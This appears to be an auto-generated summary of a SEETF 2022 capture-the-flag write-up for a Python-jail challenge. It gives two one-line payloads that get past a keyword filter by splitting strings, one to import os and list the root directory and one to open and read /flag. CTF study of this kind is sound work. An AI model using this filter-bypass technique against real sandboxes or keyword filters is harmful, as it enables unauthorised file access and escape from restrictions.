# as" "df"

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A45388F9D3408E13`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: pwn/asdf/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/pwn/asdf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

Why use a python interpreter when there are online ones?

## Concept

Why use a python interpreter when there are online ones?

## Objective

Reproduce the documented solution for as" "df" and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

python, docker

## Phases

### exploitation: Solution

To list files: To read the flag: Flag: <REDACTED_FLAG>

```python
print(__builtins__.__dict__["__impo""rt__"]("o""s").listdir("/"))
```

### exploitation: Solution (command 2)

To list files: To read the flag: Flag: <REDACTED_FLAG>

```python
print(getattr(__builtins__.__dict__["op""en"]("/fl""ag"),"re""ad")())
```

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `pwn/asdf/README.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/pwn/asdf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
